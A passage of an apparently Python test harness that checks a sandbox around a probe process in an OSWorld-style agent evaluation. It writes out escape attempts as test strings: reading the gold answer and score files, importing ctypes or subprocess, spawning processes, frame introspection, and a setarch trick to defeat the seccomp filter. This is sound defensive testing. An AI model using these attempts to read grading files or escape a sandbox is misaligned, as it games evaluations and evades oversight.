        r = run_sandboxed(hook.PROBE_PROCESS.replace(first, first + view, 1), cwd=cwd)
    finally:
        os.close(leaked)
        # A weakened sandbox (a writable bind, under a mutant, on a root host) must not leave
        # its write behind.
        try:
            os.rmdir("/usr/myco-probe-write-test")
        except OSError:
            pass
    return r


def probe_inside_port():
    """The view's desktop-direct connect targets a live server, so a refusal is the namespace's."""
    desktop, _provider = make_desktop(new_home())
    return desktop.port


def isolation_unavailable():
    """#817: no unsandboxed fallback. When the sandbox cannot be built the probe does not run,
    the desktop never sees the command, and the self-check's dump is unavailable."""
    out = {}
    base_path, here = hook.SANDBOX_PATH, os.getcwd()
    empty = tempfile.mkdtemp(prefix="no-unshare-")
    refusing = tempfile.mkdtemp(prefix="refusing-unshare-")
    fake = os.path.join(refusing, "unshare")
    with open(fake, "w", encoding="utf-8") as f:
        f.write("#!/bin/sh\necho 'unshare: unshare failed: Operation not permitted' >&2\nexit 1\n")
    os.chmod(fake, 0o755)
    # #989: the seccomp filter cannot be installed. The real unshare, started under a 32-bit
    # personality (setarch linux32, inherited into the sandbox), so the filter's installer sees an
    # architecture it has no filter for (i686, armv8l) and refuses: the probe must not run.
    def which(name):
        hits = [os.path.join(d, name) for d in base_path.split(":")
                if os.access(os.path.join(d, name), os.X_OK)]
        return hits[0] if hits else None
    assert which("setarch") and which("unshare"), "util-linux setarch and unshare are required"
    foreign = tempfile.mkdtemp(prefix="foreign-arch-unshare-")
    foreign_unshare = os.path.join(foreign, "unshare")
    with open(foreign_unshare, "w", encoding="utf-8") as f:
        f.write('#!/bin/sh\nexec %s linux32 %s "$@"\n' % (which("setarch"), which("unshare")))
    os.chmod(foreign_unshare, 0o755)
    try:
        # An interpreter whose prefix lies inside the runner's working directory (a bind of it
        # would expose that directory): only its path matters, the setup refuses before running it.
        prefix = tempfile.mkdtemp(prefix="runner-holds-prefix-")
        os.mkdir(os.path.join(prefix, "bin"))
        stand_in = os.path.join(prefix, "bin", "python3")
        with open(stand_in, "w", encoding="utf-8") as f:
            f.write("#!/bin/sh\nexit 0\n")
        os.chmod(stand_in, 0o755)
        python = sys.executable
        for name, path, cwd, exe in (
                ("noUnshare", empty, None, python),
                ("userNamespacesRefused", refusing + ":" + base_path, None, python),
                ("seccompFilterUnavailable", foreign + ":" + base_path, None, python),
                ("runnerCwdIsRoot", base_path, "/", python),
                ("runnerCwdInsideUsr", base_path, "/usr/share", python),
                ("runnerCwdHoldsInterpreter", base_path, prefix, stand_in)):
            hook.SANDBOX_PATH = path
            desktop, _provider = make_desktop(new_home())
            try:
                if cwd:
                    os.chdir(cwd)
                sys.executable = exe
                reply, status = hook.run_probe_process("127.0.0.1", desktop.port,
                                                       hook.dump_script(5))
            finally:
                sys.executable = python
                os.chdir(here)
                hook.SANDBOX_PATH = base_path
            out[name] = {"status": status, "replied": reply is not None,
                         "served": len(desktop.requests)}
        # Through the hook: the self-check arm with no sandbox gets the re-verify turn with the
        # dump unavailable, and the decision records why.
        hook.SANDBOX_PATH = empty
        try:
            r = run("self-check", [[DONE], [DONE]], [],
                    setup=lambda h: xlsx_cells(at("Desktop", "report.xlsx")(h), {"B2": 42}))
        finally:
            hook.SANDBOX_PATH = base_path
        out["throughHook"] = {"decisions": r["decisions"], "feedback": r["feedback"],
                              "envActions": r["envActions"], "served": len(r["probe"]["scripts"])}
    finally:
        os.remove(fake)
        os.rmdir(refusing)
        os.remove(foreign_unshare)
        os.rmdir(foreign)
        os.rmdir(empty)
        os.remove(stand_in)
        os.rmdir(os.path.join(prefix, "bin"))
        os.rmdir(prefix)
    return out


def probe_bites():
    desktop, _provider = make_desktop(new_home(
        lambda h: xlsx_cells(at("Desktop", "report.xlsx")(h), {"B2": 42})))
    attempts = {
        "clean": None,
        "openGold": "open(%r, 'rb').read()" % GOLD,
        "openCacheRelative": "open('cache/task-1/report_gold.xlsx', 'rb').read()",
        "posixOpenScore": "posix.read(posix.open(%r, 0), 64)" % SCORE_FILE,
        "listCwd": "posix.listdir('.')",
        "importGc": "import gc",
        "frameFromTraceback": "try:\n    raise ValueError\nexcept ValueError as e:\n"
                              "    e.__traceback__.tb_frame",
        "getframe": "sys._getframe(0)",
        "codeAttribute": "(lambda: 0).__code__",
        "importCtypes": "import ctypes",
        "importSubprocess": "import subprocess",
        "system": "posix.system('true')",
        "spawn": "posix.posix_spawn('/bin/true', ['true'], {})",
        "newAuditHook": "sys.addaudithook(lambda e, a: None)",
        "otherAddress": "socket.create_connection(('127.0.0.1', 9))",
        "connectElsewhere": "s = socket.socket()\ns.connect(('127.0.0.1', 9))",
        "compile": "compile('1', 's', 'eval')",
        "exec": "exec('1')",
    }
    base = hook.PROBE_PROCESS
    out = {}
    for name, line in attempts.items():
        hook.PROBE_PROCESS = base if line is None else base.replace(
            PROBE_ANCHOR, PROBE_ANCHOR + "\n" + line, 1)
        served = len(desktop.requests)
        GUEST_WATCH.drain()
        try:
            reply, status = hook.run_probe_process("127.0.0.1", desktop.port, hook.dump_script(5))
        finally:
            hook.PROBE_PROCESS = base
        ground = sorted({"%s/%s" % (d, n) if n else d for d, n, _m in GUEST_WATCH.drain()
                         if d in GROUND_DIRS or d in GROUND_FILES})
        out[name] = {"status": status, "replied": isinstance(reply, dict),
                     "served": len(desktop.requests) - served, "groundOpened": ground}
    return {"anchorFound": PROBE_ANCHOR in base, "attempts": out}


if LINUX:
    report["probeBoundary"] = probe_boundary()
    report["probeBites"] = probe_bites()
    report["probeInside"] = probe_inside()
    # The runner's working directory holds the ground truth, as OSWorld's does (cache/<task>).
    report["probeInsideFromGround"] = probe_inside(cwd=GROUND)
    report["probeRoutes"] = probe_routes()
    report["probeSocketFamilies"] = probe_socket_families()
    report["probeForeignAbi"] = probe_foreign_abi()
    report["probeRoutesSlowListener"] = slow_listener_control()
    # How route 1 loads _posixsubprocess on this interpreter (a built-in raises no audit event;
    # an extension module's load raises "import"), and the top directory of the interpreter's
    # prefix, which the sandbox binds (/usr for a distribution Python, /opt for setup-python's).
    report["posixsubprocessLoader"] = (
        "builtin" if "_posixsubprocess" in sys.builtin_module_names else "dynamic")
    # CPython 3.14 added the _posixsubprocess.fork_exec audit event (3.11 to 3.13 raise none).
    report["forkExecAudited"] = sys.version_info >= (3, 14)
    report["interpreterTop"] = os.path.realpath(sys.executable).rsplit("/bin/", 1)[0].split("/")[1]
    report["isolationUnavailable"] = isolation_unavailable()
    listeners_settle("report")
    report["listenerStrays"] = list(LISTENER_STRAYS)
    # The stray check bites: a record left over from no run is reported, not dropped.
    OTHER_TCP.got.append("STRAY")
    _strays = len(LISTENER_STRAYS)
    listeners_settle("bite")
    report["listenerStrayBite"] = LISTENER_STRAYS[_strays:]

long_claim = hook.gate_request("t", "r", "x" * 9000)
report["longClaimLength"] = len(long_claim["claim"])
report["nonStringClaim"] = hook.gate_request("t", "r", None)

# The stdio client against a stand-in MCP server that records what it was sent.
server = os.path.join(WORK, "fake_gate_server.py")
record = os.path.join(WORK, "server_saw.jsonl")
with open(server, "w", encoding="utf-8") as f:
    f.write(
        "import json, sys\n"
        "rec = open(sys.argv[1], 'a')\n"
        "for line in sys.stdin:\n"
        "    m = json.loads(line)\n"
        "    rec.write(json.dumps(m) + '\\n')\n"
        "    if m.get('method') == 'initialize':\n"
        "        print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result': {}}))\n"
        "    elif m.get('method') == 'tools/call':\n"
        "        r = {'apiVersion': 'myco.gate/v1', 'verdict': 'verified', 'accepted': True,"
        " 'reasonCodes': ['ORACLE_PASS']}\n"
        "        print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result':"
        " {'content': [], 'structuredContent': r, 'isError': False}}))\n"
    )
client = hook.wrap_agent(FakeAgent([[DONE]]), "gate-before-done",
                         [sys.executable, "-I", server, record, "--task", "{taskId}", "--run", "{runId}"],
                         "task-9", "run-9")
report["stdio"] = {"argv": client.gate.argv[3:], "reply": client.gate.check(
    hook.gate_request("task-9", "run-9", "done"))}
with open(record, encoding="utf-8") as f:
    report["stdio"]["serverSaw"] = [json.loads(line) for line in f]
report["stdio"]["unreachable"] = None
try:
    hook.StdioGateClient([os.path.join(WORK, "no-such-server")]).check({})
except hook.GateError as exc:
    report["stdio"]["unreachable"] = str(exc)

# N2 (#741 round 1): the runId that reaches the server is the one wrap_agent was given, sent by
# DoneGate itself on the agent's DONE (not a direct client call).
open(record, "w", encoding="utf-8").close()
wrapped = hook.wrap_agent(FakeAgent([[DONE]]), "gate-before-done",
                          [sys.executable, "-I", server, record], "task-7", "run-7")
_, passed = wrapped.predict("instruction", {"screenshot": b"s"})
with open(record, encoding="utf-8") as f:
    saw = [json.loads(line) for line in f]
report["stdio"]["throughWrap"] = {
    "actions": [a.get("action_type") for a in passed],
    "decisions": wrapped.decisions,
    "calls": [m["params"]["arguments"] for m in saw if m.get("method") == "tools/call"],
}

# N1 (#741 round 1) and N4 (round 2): the real stdio transport fails closed when the server
# exits without a reply, replies with a non-object result, or replies with a result object
# that has no structuredContent. Recorded at the client and through DoneGate.
STUB_HEAD = (
    "import json, sys\n"
    "for line in sys.stdin:\n"
    "    m = json.loads(line)\n"
    "    if m.get('method') == 'initialize':\n"
    "        print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result': {}}))\n"
    "    elif m.get('method') == 'tools/call':\n"
)
STUBS = {
    "silent": "import sys\nfor line in sys.stdin:\n    pass\n",
    "nonObject": STUB_HEAD
    + "        print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result': 'verified'}))\n",
    "noStructuredContent": STUB_HEAD
    + "        print(json.dumps({'jsonrpc': '2.0', 'id': m['id'], 'result':"
    " {'content': [{'type': 'text', 'text': 'verified'}], 'isError': False}}))\n",
}
report["stdioFailClosed"] = {}
for name, body in STUBS.items():
    path = os.path.join(WORK, "stub_%s.py" % name)
    with open(path, "w", encoding="utf-8") as f:
        f.write(body)
    argv = [sys.executable, "-I", path]
    entry = {"client": None, "clientReturned": None}
    try:
        entry["clientReturned"] = hook.StdioGateClient(argv).check(
            hook.gate_request("t", "r", "done"))
    except hook.GateError as exc:
        entry["client"] = str(exc)
    gated = hook.wrap_agent(FakeAgent([[DONE]]), "gate-before-done", argv, "t", "r")
    _, out = gated.predict("instruction", {"screenshot": b"s"})
    entry["actions"] = [a.get("action_type") for a in out]
    entry["decisions"] = gated.decisions
    report["stdioFailClosed"][name] = entry

if UPSTREAM is not None:
    report["upstream"] = {
        "accept": arms(ACCEPT_TURNS, [VERIFIED], loop="upstream", prefix="accept-"),
        "refuse": arms(REFUSE_TURNS, [REFUTED, VERIFIED], loop="upstream", prefix="refuse-"),
        "failScore": run("no-gate", ACCEPT_TURNS, [], score=0.0, loop="upstream", tag="fail-score"),
    }
    if LINUX:
        report["upstream"]["configGraded"] = config_graded("self-check", loop="upstream",
                                                           tag="config-graded")
    # Upstream's controller at the pin, read from its source: the retry behaviour the budget
    # text states, the HTTP margin, and the address a controller is built from.
    with open(os.path.join(OSWORLD, "desktop_env", "controllers", "python.py"), encoding="utf-8") as f:
        py = f.read()
    with open(os.path.join(OSWORLD, "desktop_env", "desktop_env.py"), encoding="utf-8") as f:
        de = f.read()
    run_bash = py[py.index("def run_bash_script"):py.index("def ", py.index("def run_bash_script") + 10)]
    report["upstream"]["controllerSource"] = {
        "retryTimes": "self.retry_times = %d" % hook.CONTROLLER_RETRY_TIMES in py,
        "retryInterval": "self.retry_interval = %d" % hook.CONTROLLER_RETRY_INTERVAL_S in py,
        "httpMargin": "timeout=timeout + %d" % hook.CONTROLLER_HTTP_MARGIN_S in run_bash,
        "retriesInRunBash": "for _ in range(self.retry_times):" in run_bash
        and "time.sleep(self.retry_interval)" in run_bash,
        "readTimeoutReturns": "except requests.exceptions.ReadTimeout:" in run_bash,
        "httpServerFromAddress": 'self.http_server = f"http://{vm_ip}:{server_port}"' in py,
        "envParse": "ip_ports_str.rsplit(':', 4)" in de
        and "self.controller = PythonController(vm_ip=self.vm_ip, server_port=self.server_port)" in de,
        "providerAddress": "ip_ports_str = self.provider.get_ip_address(self.path_to_vm)" in de,
        "defaultPort": "self.server_port = %d" % hook.DEFAULT_SERVER_PORT in de,
        # Round 4: the request the probe process sends is the one upstream's controller sends.
        "payloadKeys": '"script": script,\n            "timeout": timeout,\n'
                       '            "working_dir": working_dir' in run_bash,
        "endpoint": 'self.http_server + "/run_bash_script"' in run_bash
        and "headers={'Content-Type': 'application/json'}" in run_bash,
    }
    with open(os.path.join(OSWORLD, "desktop_env", "server", "main.py"), encoding="utf-8") as f:
        server_src = f.read()
    report["upstream"]["serverSource"] = {
        "route": '@app.route("/run_bash_script", methods=[\'POST\'])' in server_src,
        "readsScript": "script = data.get('script', None)" in server_src
        and "timeout = data.get('timeout', 100)" in server_src
        and "working_dir = data.get('working_dir', None)" in server_src,
    }

with open(os.path.join(WORK, "report.json"), "w", encoding="utf-8") as f:
    json.dump(report, f)
for _name in os.listdir(SCRIPTS):
    os.remove(os.path.join(SCRIPTS, _name))
os.rmdir(SCRIPTS)
